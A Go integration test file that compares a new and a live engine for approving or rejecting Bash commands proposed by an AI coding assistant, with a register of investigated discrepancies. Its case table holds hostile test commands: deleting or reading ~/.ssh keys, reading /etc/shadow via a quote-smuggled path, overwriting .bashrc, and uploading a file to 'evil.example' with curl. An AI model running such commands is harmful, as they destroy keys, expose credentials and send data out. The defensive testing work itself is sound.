//go:build integration

// This is the AGREEMENT HARNESS (spike slice 3b, harness 1): for a fixed
// table of Bash commands it evaluates BOTH the spike (Evaluate, over
// cmddesc.DefaultRegistry/DefaultPolicies/DefaultGraphPolicies) and the LIVE
// engine (setup.NewEngineForCWD, the same composition root the real
// PreToolUse hook uses) under the same fixture, and classifies every row.
//
// It carries `//go:build integration` — the repo's existing tagged-suite
// convention (README.md's "Two test suites") — because it is the one place
// in the effectpolicy package that must reach internal/hookio, internal/
// setup and internal/engine to drive the live decision path.
// The `spike-no-hookio` depguard rule (root .golangci.yml) explicitly excludes
// any "*_integration_test.go" file for exactly this reason.
package effectpolicy

import (
	"bytes"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"testing"
	"text/tabwriter"

	"github.com/phillipgreenii/claude-extended-tool-approver/internal/cmddesc"
	"github.com/phillipgreenii/claude-extended-tool-approver/internal/engine"
	"github.com/phillipgreenii/claude-extended-tool-approver/internal/evalcontract"
	"github.com/phillipgreenii/claude-extended-tool-approver/internal/hookio"
	"github.com/phillipgreenii/claude-extended-tool-approver/internal/setup"
)

// agreementCase is one row driven through BOTH engines. Unlike goldenCase it
// carries no expected Decision: the point of this harness is to observe what
// each engine actually says and classify the pair, not to assert a
// pre-decided verdict per row.
type agreementCase struct {
	name    string
	command string
	vetted  []string
}

// goldenAgreementCases is every case already in golden_test.go's table,
// carried over verbatim (command + vetted host list; the golden `want` is
// dropped — this harness classifies by comparing the two engines, not by
// checking either one against a fixed expectation).
var goldenAgreementCases = func() []agreementCase {
	out := make([]agreementCase, len(goldenCases))
	for i, gc := range goldenCases {
		out[i] = agreementCase{name: gc.name, command: gc.command, vetted: gc.vetted}
	}
	return out
}()

// extraAgreementCases adds coverage the golden table does not exercise,
// drawn from the LIVE engine's own test suites for the basenames this spike
// models (cat, head, sed, rm, cp, tee, bash, sh, xargs, curl) — see
// internal/rules/safecmds/*_test.go and internal/engine/*_test.go — adapted
// to run under fixture()'s files (README.md, script.sed, script.sh, list.txt,
// sub/) rather than copied verbatim, since the originals reference paths
// (/home/user/project/..., /etc/shadow) that either don't exist under this
// fixture or carry the same NixOS-portability hazard golden_test.go's own
// comment already flags for /etc/hosts (a real /etc/shadow read is
// host-dependent; /nix/store and ~/.ssh are the two paths already proven
// portable here, so every new case reuses those instead of /etc/*).
//
// Each is chosen to probe a specific gap or overlap between the schema-driven
// spike and the live rule chain:
//
//   - head_numeric_shorthand / head_numeric_shorthand_project: GNU `head -N`
//     (the legacy glued-digit form) was once an unknown flag the spike abstained
//     on; tc-kf5m0 models it (headSchema.NumericCount), so it now agrees.
//   - bash_n_script / sh_n_script: `-n` (noexec) is modeled in bashSchema (a
//     parse-only read of the script), so both now agree with safecmds.
//   - rm_rf_dollar_home_ssh / cp_exfil_dollar_home / tee_dollar_home: the
//     three non-cat entries from engine_integration_test.go's own
//     TestIntegration_HookBypassRegression bypass list, adapted to fixture
//     paths.
//   - cat_dollar_home_ssh_id_rsa: a dynamic ($HOME-expanded) secret path, from
//     safecmds_test.go's dynamic-secret-path table.
//   - sed_dynamic_file_e / sed_bare_var_script: sed's positional file operand
//     and its program operand, each made dynamic — two different code paths
//     in the sed schema's dynamic handling.
//   - xargs_sh_c_echo / xargs_curl_pipe / xargs_unknown_cmd_pipe: xargs child
//     reconstruction landing on a shell recursion, a registered
//     command-level interpreter, and an unregistered basename, respectively —
//     adapted from safecmds_test.go's xargs table.
//   - cp_multi_source_existing_dir: cp's documented "last positional is
//     always PathTruncate" simplification (registry.go's cpSchema comment)
//     exercised with a REAL multi-source-into-existing-directory copy, to
//     check the simplification doesn't cause a verdict divergence even though
//     it models the mechanics differently.
//   - cp_target_dir_readonly_flag: the -t/--target-directory path, distinct
//     from the golden table's plain-trailing-destination coverage.
//   - curl_head_method_vetted / curl_data_binary_at_readme: a second read-only
//     HTTP method and a second DataOrAtFile flag spelling, beyond the golden
//     table's -X/-d coverage.
//   - head_bytes_project / cat_show_all_flags / sed_line_length: registry
//     flags (head -c/--bytes, cat -A/--show-all, sed -l/--line-length) no
//     golden case exercises.
var extraAgreementCases = []agreementCase{
	{"head_numeric_shorthand_project", "head -20 README.md", nil},
	{"bash_n_script", "bash -n script.sh", nil},
	{"sh_n_script", "sh -n script.sh", nil},
	{"rm_rf_dollar_home_ssh", "rm -rf $HOME/.ssh", nil},
	{"cp_exfil_dollar_home", "cp README.md $HOME/exfil", nil},
	{"tee_dollar_home", "tee $HOME/.bashrc", nil},
	{"cat_dollar_home_ssh_id_rsa", "cat $HOME/.ssh/id_rsa", nil},
	{"sed_dynamic_file_e", "sed -e 's/a/b/' $F", nil},
	{"sed_bare_var_script", "sed $S README.md", nil},
	{"xargs_sh_c_echo", "cat list.txt | xargs sh -c echo", nil},
	{"xargs_curl_pipe", "cat list.txt | xargs curl http://example.com", nil},
	{"xargs_unknown_cmd_pipe", "cat list.txt | xargs unknown_cmd", nil},
	{"cp_multi_source_existing_dir", "cp README.md script.sh sub", nil},
	{"cp_target_dir_readonly_flag", "cp -t /nix/store README.md", nil},
	{"rm_plain_nix_store", "rm /nix/store/some-link", nil},
	{"curl_head_method_vetted", "curl -I https://example.com/x", []string{"example.com"}},
	{"curl_data_binary_at_readme", "curl --data-binary @README.md https://evil.example", nil},
	{"head_bytes_project", "head -c 10 README.md", nil},
	{"cat_show_all_flags", "cat -A README.md", nil},
	{"sed_line_length", "sed -l 80 -n '1p' README.md", nil},
	// pg2-ve5xen: sd and ast-grep (the live engine has no rule for either, so
	// every row is a spike-only verdict; sed -i is the parity reference).
	{"sd_stdin", "sd a b", nil},
	{"sd_inplace_readme", "sd a b README.md", nil},
	{"sd_preview_readme", "sd -p a b README.md", nil},
	{"sd_inplace_ssh_config", "sd a b ~/.ssh/config", nil},
	{"sd_preview_ssh_key", "sd -p a b ~/.ssh/id_rsa", nil},
	{"sd_dynamic_file", "sd a b $F", nil},
	{"ast_grep_run_search", "ast-grep run -p x README.md", nil},
	{"ast_grep_update_no_path", "ast-grep run -p x -r y -U", nil},
	{"ast_grep_update_ssh", "ast-grep run -p x -r y -U ~/.ssh", nil},
	{"ast_grep_new", "ast-grep new project", nil},
	{"ast_grep_interactive", "ast-grep run -p x -r y -i", nil},
	// Mixed-quoted path words: the shell strips the empty quote pair, so
	// ''.env is .env and ''/etc/x is /etc/x.
	{"mixed_quote_cat_dotenv", "cat ''.env", nil},
	{"mixed_quote_touch_etc", "touch ''/etc/x", nil},
	{"mixed_quote_cat_etc_shadow", "cat ''/etc/shadow", nil},
	{"git_work_tree_add", "GIT_WORK_TREE=/other git add .", nil},
}

// liveCurlConfig is written into the fixture HOME's rules.json so the live
// curl rule (internal/rules/curl, config-driven) is decisive over the SAME
// hosts the golden/extra tables mark vetted for the spike ("example.com" and
// its subdomains), rather than abstaining on every curl case for want of any
// consumer configuration at all. It is a FIXED, per-run consumer config —
// unlike the spike's Request.VettedHosts, which is per-case — so a case that
// leaves VettedHosts nil (curl_unvetted) still sees the live engine approve a
// read-only request to example.com. That is not a bug in either engine: it
// is a structural difference between a per-request concept (evalcontract
// port) and a global-config concept (rules.json), reported here as
// spike-stricter rather than agreement. See TestAgreement's doc comment.
const liveCurlConfig = `{"curl":{"allowedDomainSuffixes":["example.com",".example.com"]}}`

// buildLiveEngine installs liveCurlConfig into the fixture HOME's XDG config
// path and constructs the live engine setup.NewEngineForCWD builds for the
// real PreToolUse hook — the same composition root, over the same
// root/cwd/HOME the spike's Request uses.
func buildLiveEngine(t *testing.T, root, home string) *engine.Engine {
	t.Helper()
	t.Setenv("XDG_CONFIG_HOME", "")
	cfgDir := filepath.Join(home, ".config", "claude-extended-tool-approver")
	if err := os.MkdirAll(cfgDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(cfgDir, "rules.json"), []byte(liveCurlConfig), 0o644); err != nil {
		t.Fatal(err)
	}
	return setup.NewEngineForCWD(root)
}

// evaluateLive builds the same minimal Bash HookInput the rest of this
// module's non-integration tests use to drive a real engine (see
// internal/engine/verdict_provenance_test.go's provenanceInput and
// internal/engine/enginetest_helpers_test.go's makeBashJSON) and runs it
// through EvaluateHook, the one dispatch point real hook decisions and
// offline replay both go through.
func evaluateLive(eng *engine.Engine, cwd, command string) hookio.RuleResult {
	body, _ := json.Marshal(hookio.BashToolInput{Command: command})
	return eng.EvaluateHook(&hookio.HookInput{
		ToolName:      "Bash",
		CWD:           cwd,
		ToolInput:     json.RawMessage(body),
		HookEventName: "PreToolUse",
	})
}

// liveLabel names a hookio.Decision for this harness's table. Deliberately
// NOT hookio.Decision.String(): that method's NoOpinion->"abstain" mapping is
// a SERIALIZATION convention (persisted rows, replay diffs — see verdict.go)
// that would collide, in this table, with the spike's OWN "abstain" string
// for evalcontract.Abstain — two different concepts (chain exhaustion vs.
// model insufficiency) printed identically. This harness needs the reader to
// tell them apart at a glance.
func liveLabel(d hookio.Decision) string {
	switch d {
	case hookio.Approve:
		return "approve"
	case hookio.NoOpinion:
		return "noopinion"
	case hookio.Ask:
		return "ask"
	case hookio.Reject:
		return "reject"
	default:
		return "invalid"
	}
}

// classify assigns one of six classes to a (live, spike) verdict pair. The
// live decision vocabulary is four-valued (Approve < NoOpinion < Ask <
// Reject); the spike's is three-valued (Approve, Reject, Abstain — Ask is in
// evalcontract's vocabulary but nothing in the spike ever emits it). Note
// that hookio.RuleResult already folds BOTH "no rule recognized this leaf"
// (chain exhaustion / not-applicable) and an explicit rule-level abstention
// into the single Decision value NoOpinion (hookio.MostRestrictive's fold;
// see setup.NewEngineForCWD/engine.EvaluateHook), so this function cannot
// and does not distinguish those two live causes by Decision alone — a row's
// spike_reason / live column (which also carries the deciding Module) is
// what a reader consults to tell them apart. The function below is a total,
// exhaustive case analysis over all 4x3 = 12 combinations, in this
// precedence order:
//
//  1. agree: live=Approve AND spike=Approve — both silently green-light it.
//  2. spike-stricter: live=Approve AND spike != Approve (spike Abstains or
//     Rejects something the live chain would silently approve). SAFE
//     direction: the spike is pickier than production. Reported, never
//     asserted against.
//  3. looser-than-reject: live in {Reject, Ask} AND spike=Approve — the
//     spike silently approves something the live chain reached a DECISIVE
//     non-approving verdict on (a hard Reject, or a question live wanted a
//     human to answer). This is the more severe of the two looser classes:
//     live did not merely decline to opine, it affirmatively said no or
//     asked. THE SAFETY PROPERTY: TestAgreement asserts this class is always
//     empty unless the row is registered in knownSpikeLooser.
//  4. looser-than-abstain: live=NoOpinion AND spike=Approve — the spike
//     silently approves something the live chain has NO opinion on (chain
//     exhaustion or an explicit rule abstention — see the note above; either
//     way NoOpinion re-engages Claude Code's own prompt exactly like Ask
//     does; see engine_integration_test.go's own bypass-suite comment,
//     "Abstain re-engages Claude's own prompt", and hookio's Decision doc,
//     "Approve is LEAST restrictive — a green light that suppresses Claude
//     Code's own permission prompt"). Also a HARD FAILURE unless registered
//     — the severity split from case 3 is for the OPERATOR'S triage
//     (a live Reject/Ask is a stronger prior that live's model is right than
//     live simply never having formed an opinion), not a relaxation: an
//     unregistered row in EITHER class 3 or class 4 fails TestAgreement.
//  5. agree: live=Reject AND spike=Reject — both decisively forbid it.
//  6. spike-stricter: spike=Reject AND live in {NoOpinion, Ask} (neither
//     Approve nor Reject) — the spike reaches a firm forbidden verdict where
//     the live chain only deferred or asked. Still SAFE (more restrictive),
//     folded into the same class as case 2 for the same reason: it demotes
//     nothing, it only says no where production said "I don't know" or "ask
//     a human".
//  7. spike-underinformed: live=Reject AND spike=Abstain — the live chain
//     found a concrete forbidden effect the spike's model has no basis to
//     flag (no policy fired Forbidden, so it merely Abstains). Distinct from
//     spike-stricter: the spike is NOT being extra cautious here, it simply
//     has a blind spot. Still SAFE (Abstain never approves), but it is a real
//     gap in what the spike currently understands and is reported as such.
//  8. both-undecided: everything left — live in {NoOpinion, Ask} AND
//     spike=Abstain. Neither engine reached a decisive Approve or Reject.
func classify(live hookio.Decision, spike evalcontract.Decision) string {
	switch {
	case live == hookio.Approve && spike == evalcontract.Approve:
		return "agree"
	case live == hookio.Approve:
		return "spike-stricter"
	case spike == evalcontract.Approve && (live == hookio.Reject || live == hookio.Ask):
		return "looser-than-reject"
	case spike == evalcontract.Approve:
		return "looser-than-abstain"
	case live == hookio.Reject && spike == evalcontract.Reject:
		return "agree"
	case spike == evalcontract.Reject:
		return "spike-stricter"
	case live == hookio.Reject:
		return "spike-underinformed"
	default:
		return "both-undecided"
	}
}

// spikeLooserEntry is one REGISTER row: the looser CLASS this harness
// observed for the case (see classify) and the CAUSE, root-caused down to
// the spike's design (never a harness-construction error). Recording the
// class alongside the cause lets TestAgreement notice when a registered
// row's real class DRIFTS — e.g. a later change to either engine turns a
// live NoOpinion into a live Reject for the same case — which would silently
// change which severity bucket the row belongs to while the register still
// spoke of the old one. A drifted entry is STALE and must be re-investigated
// and re-registered under its new class, not left as-is.
type spikeLooserEntry struct {
	Class string
	Cause string
}

// knownSpikeLooser is a REGISTER of looser-than-reject / looser-than-abstain
// rows this harness has already investigated down to a root cause in the
// SPIKE'S DESIGN. It is not a suppression: a listed row still classifies,
// prints, and golden-diffs into its class in the table exactly like any
// other — only the hard test FAILURE is deferred for these specific, named
// cases, and only when the row's OBSERVED class still matches what is
// registered here. Any looser row not in this map, or whose registered
// Class no longer matches the harness's own classify() output, fails
// TestAgreement immediately.
//
// bash_c_cat_readme / bash_c_bash_c_cat_readme share one root cause, found by
// this harness (spike slice 3b): evaluate.go folds Approve whenever every
// recursed Command node is Permitted (by design since slice 1's doc comment
// on Evaluate), and the shell-dialect interpreter (slice 2b) recurses into
// ANY `bash -c`/`sh -c` program at any depth. Production's safecmds rule, by
// contrast, only auto-clears a `sh|bash -c` script when it is reached
// THROUGH xargs (safecmds.go's dedicated "xargs sh -c" branch) or carries
// `-n` (syntax-check-only, hasBashSyntaxCheckFlag) — a BARE top-level
// `bash -c '<script>'` matches no rule in setup.RuleChain at all and the
// chain exhausts to NoOpinion (confirmed empirically: no rule's stderr trace
// line fires for that leaf). The spike is therefore MORE PERMISSIVE than
// today's production engine for this one shape, independent of how well it
// understands the RECURSED content — the load-bearing finding this whole
// harness exists to surface.
//
// The five `git` rows and the one redirect row were added by slice 3d, after
// 3a's git support and 3c's redirect-fact support were cherry-picked onto
// this branch alongside 3b's harnesses — see each entry's Cause for the
// per-row root cause (read from both engines' source, no verdict changed on
// either side to make these agree).
// sdAstGrepLooserCause is the shared Cause of the sd and ast-grep register rows.
// procSubLooserCause: the live per-command rule chain abstains on any
// process substitution; the effect graph judges each producer as its own
// command and drops only the consumer's fabricated /dev/fd read, so an
// approvable producer set approves. Intended direction of the new engine;
// every secret, write, network or unmodeled producer still does not approve.
const procSubLooserCause = "process-substitution inputs are modeled as content flow from each producer node " +
	"(effectgraph.dropProcSubInputOperands); the live rule chain has no rule for them and abstains"

const sdAstGrepLooserCause = "pg2-ve5xen: sd and ast-grep are classified only by the schema registry; " +
	"the legacy rule chain has no rule for them (NoOpinion), by design (registry-only scope)."

var knownSpikeLooser = map[string]spikeLooserEntry{
	// The live rule chain does not consult RemotePaths coverage, so it abstains
	// on a remote read piped through a filter; the engine approves once the
	// operator's wildcard read-only entry covers the remote path. Intended
	// direction: the ssh connection node adds no abstain of its own.
	"ssh_vetted_wildcard_remote_filter_approves": {
		Class: "looser-than-abstain",
		Cause: "operator RemotePaths coverage of the remote path approves a vetted-host remote read; the live rule chain has no RemotePaths notion and abstains",
	},
	// pg2-ve5xen: sd and ast-grep exist only in the schema registry. The legacy
	// per-command rule chain has no rule for either (deliberately not mirrored
	// into safecmds.go, which would bypass the schema's -p/-U logic), so the live
	// engine abstains where the schema approves a read-class or workspace-write
	// shape. This is the intended direction of the new engine, not a regression.
	"procsub_diff_two_producers_approves":        {Class: "looser-than-abstain", Cause: procSubLooserCause},
	"procsub_diff_ssh_producers_vetted_approves": {Class: "looser-than-abstain", Cause: procSubLooserCause},
	"procsub_remote_producers_approve":           {Class: "looser-than-abstain", Cause: procSubLooserCause},
	"sd_stdin":                                   {Class: "looser-than-abstain", Cause: sdAstGrepLooserCause},
	"sd_inplace_readme":                          {Class: "looser-than-abstain", Cause: sdAstGrepLooserCause},
	"sd_preview_readme":                          {Class: "looser-than-abstain", Cause: sdAstGrepLooserCause},
	"ast_grep_run_search":                        {Class: "looser-than-abstain", Cause: sdAstGrepLooserCause},
	"ast_grep_update_no_path":                    {Class: "looser-than-abstain", Cause: sdAstGrepLooserCause},
	"bash_c_cat_readme": {
		Class: "looser-than-abstain",
		Cause: "spike recurses into a bare top-level `bash -c` and approves once the " +
			"recursed leaf is permitted; production's safecmds only auto-clears sh|bash -c " +
			"reached through xargs or under -n, so a bare `bash -c 'cat README.md'` reaches " +
			"chain exhaustion (NoOpinion) in production today. Slice 3v (tc-lc8f item 4c; " +
			"tc-ife3 item 1) ratifies the recursion itself and its worst-of fold as CORRECT " +
			"per the operator ruling (Phillip, 2026-09-07, verbatim, recorded on tc-ife3/" +
			"tc-vn5z): \"bash -c should recurse and return worst. ie any rejextion rejects.\" " +
			"This row's looseness is a SEPARATE, unaddressed gap — production has no rule at " +
			"all for a bare top-level `bash -c`, independent of how the spike folds whatever " +
			"it finds inside — and stays registered under the same cause until production is " +
			"taught (not in this slice).",
	},
	"bash_c_bash_c_cat_readme": {
		Class: "looser-than-abstain",
		Cause: "same root cause as bash_c_cat_readme, one recursion level deeper " +
			"(bash -c wrapping another bash -c): the spike's recursion is depth-general " +
			"(up to maxChildDepth); production has no top-level bash -c rule at any depth. " +
			"Slice 3v's operator ruling (see bash_c_cat_readme's Cause, cited verbatim there) " +
			"ratifies this depth-general recursion and its worst-of fold; the looseness here is " +
			"the same unaddressed production gap, unchanged by that ruling.",
	},
	"bash_c_cat_readme_pipe_tee": {
		Class: "looser-than-abstain",
		Cause: "same root cause as bash_c_cat_readme: a bare top-level `bash -c 'cat README.md'` " +
			"matches no production rule (safecmds only auto-clears sh|bash -c reached through " +
			"xargs or under -n) and reaches chain exhaustion (NoOpinion). Slice 3g's new " +
			"child-stdout->parent-stdout flow edge (build.go's deriveFlows) does not change this " +
			"row's class: it only lets the graph-level content-flow policy see the pipe to `tee` " +
			"correctly (there is no network sink here, so that policy has nothing to say either " +
			"way) — the looser verdict was already present on the un-piped bash_c_cat_readme case " +
			"and piping the (still-bare) `bash -c` into `tee` does not engage any production rule " +
			"that would have caught it. Slice 3v's operator ruling (see bash_c_cat_readme's Cause) " +
			"ratifies the recursion/worst-of fold this row also exercises; the looseness is the " +
			"same unaddressed production gap, unchanged by that ruling.",
	},
	"bash_c_bash_c_cat_readme_pipe_tee": {
		Class: "looser-than-abstain",
		Cause: "same root cause as bash_c_bash_c_cat_readme (two recursion levels, no production " +
			"rule for a bare top-level bash -c at any depth), piped into `tee` for the same reason " +
			"bash_c_cat_readme_pipe_tee is registered rather than a new cause: slice 3g's flow " +
			"edges make the graph correctly see the pipe, they do not add a production rule. " +
			"Slice 3v's operator ruling (see bash_c_cat_readme's Cause) ratifies the recursion/" +
			"worst-of fold; the looseness is the same unaddressed production gap.",
	},
	"bash_c_approve_two_reads": {
		Class: "looser-than-abstain",
		Cause: "same root cause as bash_c_cat_readme (a bare top-level `bash -c` matches no " +
			"production rule and reaches chain exhaustion, NoOpinion), now pinned as a two-statement " +
			"`;`-list case by slice 3v (tc-lc8f item 4c; tc-ife3 item 1) per the operator ruling " +
			"(Phillip, 2026-09-07, verbatim, recorded on tc-ife3/tc-vn5z): \"bash -c should recurse " +
			"and return worst. ie any rejextion rejects.\" The ruling governs the FOLD over recursed " +
			"children (worst-of), not whether production has a bare-bash-c rule at all — that gap is " +
			"unchanged from slice 3b/3g and stays registered under the same cause. Every REJECT-shaped " +
			"sibling this slice added (bash_c_reject_first_stmt, _last_stmt, _or_true, _and_true, " +
			"_pipe_tee, _nested_bash_c, _subshell, _beats_insufficient, and sh_c_reject_rm_nix_store) " +
			"classifies spike-stricter (live=NoOpinion, spike=Reject) and needs no register entry; " +
			"bash_c_abstain_insufficient_sibling classifies both-undecided for the same reason. Only " +
			"this all-Approve row is looser, and only because it is, at bottom, still an unregistered " +
			"bare `bash -c` — the worst-of fold this slice verifies did not change that.",
	},
	// git_push_force_dry_run / git_push_dry_run_force were registered here
	// (looser-than-reject: live=Reject, spike=Approve) because
	// TransformDryRun used to STRIP every EffectRemote in remoteMutationOps
	// unconditionally, whichever flag order applied it, so no EffectRemote
	// ever reached RemoteMutation and the leaf Approved outright. Slice 3w
	// (tc-lc8f item 4d; tc-ife3 item 2) resolves this per an operator ruling
	// (Phillip, 2026-09-07, verbatim, recorded on tc-ife3/tc-vn5z): "git push
	// force shiuld be abstain with -n as nothong happens." TransformDryRun
	// now MARKS (DryRun=true) a forbidden-class EffectRemote instead of
	// stripping it, and RemoteMutation judges a DryRun-marked force-push/
	// delete-ref as Unknown — so both rows (and the new flag-order/spelling
	// variants git_push_dry_run_f_short, git_push_f_lease_dry_run,
	// git_push_delete_dry_run) now classify spike=Abstain against
	// live=Reject, which is classify()'s "spike-underinformed" class (case 7
	// above), NOT looser-than-reject: Abstain never approves, so it is SAFE
	// and reported without assertion. Their entries are deleted — same
	// housekeeping slice 3i's git_clean_n/git_clean_nd removal already
	// established: the register must not carry a row the harness no longer
	// classifies as looser, since a stale entry for a non-looser row would
	// otherwise sit here silently (TestAgreement's Class-mismatch check only
	// fires for rows that ARE STILL looser-than-reject/looser-than-abstain).
	// git_clean_n / git_clean_nd were registered here (slice 3d) as
	// looser-than-abstain: the spike's gitCleanSchema modeled `-n`/`--dry-run`
	// as a TransformDryRun that stripped the implicit `PathDelete "."`, so the
	// spike Approved where production's uniform operator-ruled Abstain
	// (pg2-4yy4r item 3, pg2-u0e0c) had no opinion. tc-z806.4 removed those
	// two flags from gitCleanSchema (unknown flag => insufficient => Abstain),
	// so both rows are now both-undecided and their entries are deleted —
	// the register must not carry rows the harness no longer classifies as
	// looser (TestAgreement would flag a Class mismatch only for rows that
	// ARE looser; a stale entry for a non-looser row would otherwise sit
	// here silently).
	// git_clean_f / git_clean_fd_pathspec were registered (slice 3d) as
	// looser-than-abstain and recorded as an open POLICY QUESTION: the spike
	// auto-approved `git clean -f` whenever the CWD was a read-write zone,
	// while production's uniform ruling (pg2-u0e0c) abstains because deleting
	// untracked files is irreversible and the zone test alone does not
	// capture that. The operator answered that question on tc-z806
	// (2026-09-07): a delete of a writable-but-not-deletable path abstains by
	// default. tc-z806.1's DeleteAccess policy implements it, both rows are
	// now both-undecided, and their entries are deleted here (the register
	// must not carry rows the harness no longer classifies as looser).
	"jq_args": {
		Class: "looser-than-abstain",
		Cause: "internal/rules/safecmds/safecmds.go's jq branch calls programOperand(\"jq\", " +
			"fileArgs, nil) with live=nil — fileArgs is the SkipJqValueFlags-filtered slice, not " +
			"index-aligned with pc.ArgLiveExpansion, so operandLive is the fully conservative " +
			"`true` (programOperand's doc: \"the historical, fully-conservative reading\"). The " +
			"filter operand `$ARGS` is then a program that is ITSELF a bare `$`-expansion-looking " +
			"token, which programOperand's doc says is \"indistinguishable from a path and is " +
			"refused\" — live NoOpinion, even though the single quotes mean the shell never " +
			"expands it and jq's `$ARGS` is jq's own named-arguments object. The spike reads the " +
			"parser's fact instead (cmdparse's ArgLiveExpansion is false for a single-quoted " +
			"word), so the Leading Literal filter is static and, with `--args` turning the " +
			"remaining positionals into Literal strings (RestOverride), no path effect exists and " +
			"the leaf Approves. Same family as cat_redirect_single_quoted_literal (slice 3c): the " +
			"spike is the more precise engine here; production's jq branch could be given the " +
			"aligned live slice, which is a production-side fix, not a spike relaxation.",
	},
	"gofmt_w_readme": {
		Class: "looser-than-abstain",
		Cause: "production has NO gofmt rule at all: gofmt is not in safecmds' safeReadCmds (it " +
			"is not a read-only command) and no other module in setup.RuleChain names it, so " +
			"`gofmt -w README.md` reaches chain exhaustion — the live column carries no module. " +
			"The spike's gofmtSchema (slice 3n) models `-w` as TransformInPlace, the identical " +
			"shape sedSchema gives `sed -i` — a modify of each path operand — and README.md is a " +
			"writable project file, so DeleteAccess is not involved and NoWriteToReadOnlyPath " +
			"Permits it. Production approves the sed -i spelling of the same write " +
			"(sed_inplace_readme classifies agree), so this row is not a new class of write the " +
			"spike lets through; it is a command production never modeled. Recorded as looser " +
			"because it IS a write production would have deferred to Claude Code.",
	},
	"cd_nix_store_subshell_mkdir": {
		Class: "looser-than-abstain",
		Cause: "internal/engine/engine.go's per-leaf loop threads currentCWD LINEARLY across " +
			"every leaf of the expression: on a `cd`/`pushd` leaf with one non-`-`, non-`~` " +
			"argument it sets currentCWD (and currentPathEval = basePE.WithCWD) for ALL later " +
			"leaves, without consulting cmdparse's SubshellScope — so `(cd /nix/store) && " +
			"mkdir -p x` is judged with the mkdir at /nix/store, whose x is a read-only-zone " +
			"write safecmds defers (NoOpinion). The shell runs the parenthesised cd in a " +
			"SUBSHELL, so the real mkdir happens in the original directory. The spike's builder " +
			"(effectgraph/build.go interpretRange, slice 3o) keys its CWD state by the parser's " +
			"SubshellScope path and a subshell's cd never reaches the enclosing list, so mkdir " +
			"is judged at the base CWD — writable — and Approves. The spike is the more precise " +
			"engine here (it reads the parser's scope fact production's loop ignores); the " +
			"production-side fix would be to thread currentCWD per SubshellScope.",
	},
	"cd_nix_store_pipeline_mkdir": {
		Class: "looser-than-abstain",
		Cause: "same root cause as cd_nix_store_subshell_mkdir: engine.go's linear currentCWD " +
			"threading also ignores PipelineID, so a cd that is one stage of a multi-stage " +
			"pipeline (`cd /nix/store | cat`) — which bash runs in that stage's own subshell — " +
			"is applied to every later leaf, and `mkdir -p x` is judged at /nix/store and " +
			"deferred. The spike confines a pipeline stage's cd to that stage (interpretRange " +
			"counts stages per PipelineID) and judges mkdir at the base CWD: Approve.",
	},
	"assign_cmdsubst_approves": {
		Class: "looser-than-abstain",
		Cause: "pg2-dbrsg (commit 4fa66d12) taught the spike to model an assignment-only leaf " +
			"(`X=...`) as an env:set effect and to lower the value's command substitutions into " +
			"scopes graded by the same effect analysis as any command; the golden table and this " +
			"register were not updated then (pg2-rrdwz). Production has no rule that approves an " +
			"assignment-only leaf: engine.go's command-less-leaf branch judges the substitution " +
			"(`git rev-parse --show-toplevel` is a safe read) but the leaf itself ends with " +
			"\"env assignments only, no rule has an opinion (nothing is executed)\" — even a plain " +
			"`X=foo` — so the whole expression is NoOpinion and defers to claude-code. The spike's " +
			"approve is sound here: the only effects are an env:set of a non-shell-behaviour " +
			"variable (IFS/CDPATH/GIT_DIR/... are guarded by EnvAssignment policy, see " +
			"assign_persistent_ifs_abstains and assign_persistent_git_dir_rejects) and a read-only " +
			"substitution, and a destructive substitution still abstains " +
			"(assign_cmdsubst_rm_abstains). Production-side fix, if wanted: give engine.go's " +
			"assignment-only leaf an approving rule.",
	},
	"assign_cmdsubst_pnwf_land_plan_approves": {
		Class: "looser-than-abstain",
		Cause: "same root cause as assign_cmdsubst_approves (pg2-dbrsg), now for the plugin-instructed " +
			"`landing=$(pnwf land-plan feature-x)` (pg2-aj84b; operator ruling pg2-cjfpy, Phillip, " +
			"2026-10-04: \"any command which is supposed to work as part of a skill should be " +
			"autoapproved\"): production has no rule that approves an assignment-only leaf, so the " +
			"expression is NoOpinion and defers to claude-code, while the spike grades the " +
			"substitution (pnwf land-plan is a schema-modeled, effect-free verb) and approves " +
			"exactly because every command inside approves. The P15 report for this change is " +
			"testdata/p15/assign-substitution.md; an inner command that abstains still abstains " +
			"(assign_cmdsubst_unmodeled_verb_abstains, assign_cmdsubst_live_positional_abstains).",
	},
	"assign_cmdsubst_pnwf_resolve_jq_approves": {
		Class: "looser-than-abstain",
		Cause: "same root cause as assign_cmdsubst_pnwf_land_plan_approves, with a pipeline inside the " +
			"substitution (`pnwf resolve | jq -r ...`): the spike approves iff every pipeline stage " +
			"approves (assign_cmdsubst_pipe_unmodeled_stage_abstains pins the abstaining stage).",
	},
	"assign_cmdsubst_env_u_pn_info_jq_approves": {
		Class: "looser-than-reject",
		Cause: "pg2-aj84b: production's env-vars rule REJECTS a persistent assignment whose value is a " +
			"command substitution it cannot verify (\"value is unverifiable and stays so however " +
			"rephrased or run. Use a literal\"), and it has no schema for `pn workspace info`; the " +
			"spike grades the substitution instead (`env -u NAME` is a modeled env-unset wrapper and " +
			"`pn workspace info --json` a schema-modeled effect-free verb) and approves because every " +
			"command inside approves, as the pg2-cjfpy ruling directs for skill-instructed forms. " +
			"Not a new class of effect: the same command typed on its own already abstains in " +
			"production rather than rejecting, and a destructive inner command still abstains " +
			"(assign_cmdsubst_env_u_rm_abstains).",
	},
	"case_assign_arm": {
		Class: "looser-than-abstain",
		Cause: "same root cause as assign_cmdsubst_approves (pg2-dbrsg, commit 4fa66d12): the spike " +
			"models a `case` statement's subject and patterns as inert data leaves and its arm's " +
			"assignment (`p=\"$W/$p\"`) as an env:set of a non-shell-behaviour variable, so every " +
			"node is permitted and it Approves; production's assignment-only arm leaf ends with " +
			"\"env assignments only, no rule has an opinion\" and the expression is NoOpinion " +
			"(deferred to claude-code). Not a new class of write: the arm executes nothing and " +
			"sets one ordinary variable.",
	},
	"cat_redirect_single_quoted_literal": {
		Class: "looser-than-abstain",
		Cause: "internal/engine/engine.go's isDynamicRedirectTarget is a RAW-TEXT heuristic " +
			"(`strings.ContainsAny(path, \"$`\")`) applied to the redirection target string as " +
			"WRITTEN, so `'$literal'` — a single-quoted, non-expanding literal filename whose bytes " +
			"merely contain a `$` — is misclassified dynamic; evaluateRedirections cannot resolve it " +
			"as a literal (cmdparse.ExpandInCommand only resolves an ambient variable BINDING, not " +
			"an unbound name) and falls through to a NoOpinion (\"redirection: dynamically-expanded " +
			"target $literal (deferred to claude-code)\"). The spike's redirectionEffect " +
